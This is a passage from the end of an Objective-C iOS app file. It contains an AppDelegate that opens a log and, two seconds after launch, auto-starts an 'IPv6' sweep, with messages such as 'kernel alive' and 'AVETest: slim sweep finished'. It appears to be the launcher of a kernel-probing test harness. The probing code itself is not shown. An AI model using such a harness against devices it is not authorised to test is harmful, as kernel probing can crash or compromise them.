        sum_line("=== SWEEP COMPLETE - kernel alive ===");
        printf("[i] AVETest: slim sweep finished\n");
    });
}
@end

@interface AppDelegate : UIResponder <UIApplicationDelegate>
@property(nonatomic, strong) UIWindow *window;
@end

@implementation AppDelegate
- (BOOL)application:(UIApplication *)application didFinishLaunchingWithOptions:(NSDictionary *)launchOptions
{
    oursword_open_log();
    self.window = [[UIWindow alloc] initWithFrame:[UIScreen mainScreen].bounds];
    self.window.rootViewController = [RootVC new];
    [self.window makeKeyAndVisible];
    printf("[i] AVETest: shell up, auto-starting slim sweep in 2s\n");
    dispatch_after(dispatch_time(DISPATCH_TIME_NOW, 2 * NSEC_PER_SEC),
                   dispatch_get_main_queue(), ^{
        [(RootVC *)self.window.rootViewController runIPv6];
    });
    return YES;
}
@end

int main(int argc, char *argv[])
{
    @autoreleasepool {
        return UIApplicationMain(argc, argv, nil,
                                 NSStringFromClass([AppDelegate class]));
    }
}
